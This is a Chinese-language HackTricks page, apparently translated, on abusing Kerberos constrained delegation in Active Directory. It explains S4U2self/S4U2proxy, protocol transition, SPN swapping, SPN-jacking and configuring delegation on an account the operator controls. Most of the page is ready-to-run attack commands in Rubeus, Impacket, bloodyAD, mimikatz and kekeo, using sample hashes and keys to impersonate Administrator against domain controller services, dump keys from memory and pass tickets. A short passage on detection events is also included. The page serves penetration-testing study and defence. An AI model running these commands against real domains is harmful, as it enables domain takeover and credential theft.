# <span class="translation-source-anchor" id="constrained-delegation"></span>受约束委派

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>受约束委派

使用此功能，域管理员可以**允许**一台计算机针对某台计算机上的任何**服务** **冒充用户或计算机**。

- **代表用户向自身发起服务请求（_S4U2self_）：** 任何**拥有 SPN 的服务帐户**通常都可以代表任意用户获取发给自身的 TGS。如果该帐户在 _userAccountControl_ 中还设置了[TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>)（T2A4D），那么该 TGS 就是**可转发**的，因此协议转换对**经典受限委派**直接有用。
- **代表用户向代理服务发起请求（_S4U2proxy_）：** **服务帐户**可以代表用户获取发给**msDS-AllowedToDelegateTo**中所列 SPN 的 TGS。S4U2Proxy 使用的证据票据必须是发给委派服务的**可转发**票据：可以是从受害者处捕获的真实客户端到服务票据，也可以是通过**S4U2Self + T2A4D**生成的票据。

**注意**：如果用户在 AD 中被标记为“_帐户敏感，无法委派_”，或是**受保护用户**组的成员，通常就**无法通过受限委派冒充**该用户。在现代域中，针对启用了委派的帐户时，优先使用**AES**凭据，而不要只假设使用 RC4。

这意味着，如果你**攻破服务的哈希**，就可以**冒充用户**，并代表他们通过指定的计算机获得对任何**服务**的**访问权限**（可能导致**提权**）。

此外，你**获得的访问权限并不只限于用户可以冒充的服务，还包括任何服务**，因为系统不会检查 SPN（即请求的服务名称；票据中的这部分未加密或签名）。因此，如果你可以访问**CIFS 服务**，例如使用 Rubeus 的`/altservice`标志，也可以访问**HOST 服务**。**Impacket getST -altservice**及其他工具也会利用相同的 SPN 置换漏洞。

此外，利用**DCSync**需要在 DC 上拥有**LDAP 服务访问权限**。

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**操作人员提示：** 审查**gMSA/sMSA**时，不要仅凭**ADUC**或 BloodHound 截图作判断。这些帐户通常不会显示常见的“委派”选项卡，因此请直接枚举原始的 **`userAccountControl`** 和 **`msDS-AllowedToDelegateTo`** 属性。

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>协议转换与仅限 Kerberos 的受限委派

如果被攻陷的帐户设置了**T2A4D**，通常只需服务密钥/TGT 即可完成完整的 **`S4U2Self -> S4U2Proxy`** 链。<sup>[[2]](#references)</sup>

如果该帐户只有 **`msDS-AllowedToDelegateTo`**（经典的 **“仅使用 Kerberos”** 模式），委派仍可能被滥用，但 S4U2Proxy 的证据票据必须是发给委派服务的**可转发用户到服务票据**。一种方法是从**LSASS/ccache**捕获受害者的 TGS，并将其传入第二阶段（Rubeus 中的`/tgs:`）。**不可转发**的 S4U2Self 票据对于经典受限委派**不**够用；如果这是你唯一的证据票据，请改为检查[基于资源的受限委派](resource-based-constrained-delegation.md)。<sup>[[2]](#references)</sup>

另一种有条件的路径是先通过[RBCD](resource-based-constrained-delegation.md)跳转到委派服务：如果由此为目标用户和服务生成了**可转发**票据，就可以测试该票据能否作为后续仅限 Kerberos 的 S4U2Proxy 跳转的证据。请确认第一张票据的标志、委派服务的 SPN、其目标允许列表，以及任何用户委派限制；仅控制 RBCD 属性并不能证明第二跳可行。

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>跨域受限委派说明（2025 年及以后）

自 **Windows Server 2012/2012 R2** 起，KDC 便通过 S4U2Proxy 扩展支持**跨域/林的约束委派**。现代版本（Windows Server 2016–2025）保留了此行为，并增加两个 PAC SID，用于指示协议转换：<sup>[[1]](#references)</sup>

- 用户正常完成身份验证时为 `S-1-18-1`（**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**）。
- 服务通过协议转换声明身份时为 `S-1-18-2`（**SERVICE_ASSERTED_IDENTITY**）。

使用跨域协议转换时，预期 PAC 中包含 `SERVICE_ASSERTED_IDENTITY`，以确认 S4U2Proxy 步骤已成功。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Impacket / Linux 工具（altservice 和完整 S4U）

近期版本的 Impacket（0.11.x+）提供与 Rubeus 相同的 S4U 链和 SPN 交换功能：<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

如果你更倾向于先伪造用户 ST（例如，手头只有离线哈希），可将 **ticketer.py** 与 **getST.py** 配合使用，以执行 S4U2Proxy。若你已有可用的 ccache，只需为同一主机交换服务类，`tgssub.py` 也很实用。有关当前已知问题（伪造的 ST 与 SPN 密钥不匹配时出现 KRB_AP_ERR_MODIFIED），请参阅 Impacket 未解决的问题 #1713。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPN 劫持：重定向约束委派目标

传统的约束委派在 `msDS-AllowedToDelegateTo` 中授权的是一个 **SPN 字符串**，而非不可变的目标 SID。执行 S4U2Proxy 时，KDC 会解析当前拥有该 SPN 的帐户，并使用该帐户的长期密钥加密服务票证。因此，控制委派帐户并对另一个服务/计算机帐户拥有 `WriteSPN` 权限，即可重定向未更改的委派约束，而无需 `SeEnableDelegationPrivilege`。<sup>[[5]](#references)[[6]](#references)</sup>

有两种变体：<sup>[[5]](#references)</sup>

- **幽灵 SPN 劫持：** 由于 SPN 原所有者已被删除、重命名或移除了该 SPN，允许使用的 SPN 已无人持有。将其直接添加到所需的目标帐户即可。
- **活动 SPN 劫持：** 该 SPN 仍归某个源帐户所有。重复 SPN 验证通常会阻止将其写入目标帐户，因此需要对两个对象都拥有 `WriteSPN` 权限：从源帐户移除 SPN，将其添加到目标帐户，获取票证，然后恢复原有注册。

以下抽象化的 Linux 流程会迁移一个获准使用的 SPN，以遭入侵的委派主体执行 S4U，并将票证的服务名称改写为新目标上的可用服务。<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice` 是第二个独立的原语。S4U2Proxy 票证是为当前拥有 `$DELEGATED_SPN` 的帐户加密的；由于票证服务名称（`sname`）位于加密票证正文之外， 工具可以将其替换为另一个服务类/主机名，前提是该服务使用同一个帐户密钥。SPN 劫持首先改变保护票证的**帐户密钥**，而服务类替换则改变**出示该票证的目标位置**。<sup>[[5]](#references)[[6]](#references)</sup>

对于活动劫持，应在获取票证后立即反向执行这两次 LDAP 写入，以免影响合法服务。在启用了计算机帐户审计的 DC 上，排查 Security 事件 **4742**：其中 `servicePrincipalName` 从一台计算机移除后，短时间内又添加到另一台计算机，尤其是 SPN 主机名与目标的 `dNSHostName` 不一致时。结合事件 **4769** 进行分析：S4U2Self 将同一帐户同时作为客户端和服务，而 S4U2Proxy 会填入**已传递服务**。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>在受控帐户上配置委派

此方法要求对计算机或服务帐户的委派属性拥有**有效写入权限**（例如 `GenericAll`，或先有 `WriteDACL` 权限再更改 ACL），**并且**执行 LDAP 更改的帐户还必须拥有用户权限 `SeEnableDelegationPrivilege`。修改 `msDS-AllowedToDelegateTo` 时，Microsoft 要求具备该权限；仅有对象控制权并不能绕过此要求。在使用 LDAP 客户端（如 **bloodyAD**）设置协议转换 委派之前，请检查这两个前提条件。<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

即使 `ms-DS-MachineAccountQuota` 为零，现有计算机帐户仍可能是候选对象；该配额限制的是默认的新建计算机方式，而非对现有对象的权限。要使用已配置的委派，你还需要控制委派帐户的密钥或密码、有效的服务主体名称，以及凭据可委派的目标用户。必须分别检查这些条件和对目录的有效访问权限。

- 步骤 1：**获取允许服务的 TGT**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> 即使不是计算机上的 SYSTEM，也有**其他方法可以获取 TGT 票据**或**RC4**或**AES256**，例如 Printer Bug、无约束委派、NTLM 中继以及滥用 Active Directory 证书服务
>
> **只要拥有该 TGT 票据（或其哈希），无需攻陷整台计算机即可实施此攻击。**

- 步骤 2：**获取模拟用户访问该服务的 TGS**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**更多信息请参阅 ired.team。**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)以及 [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Kerberos 约束委派概述（Microsoft Learn，2025）](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [滥用 Impacket 委派（第 2 部分）：约束委派（Black Hills，2025）](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Kerberos 约束委派（ired.team）](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity 毁了域：Kerberos 攻击概述（SpecterOps）](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir - SPN-jacking：WriteSPN 滥用中的边缘情况](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf - HTB 海盗](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
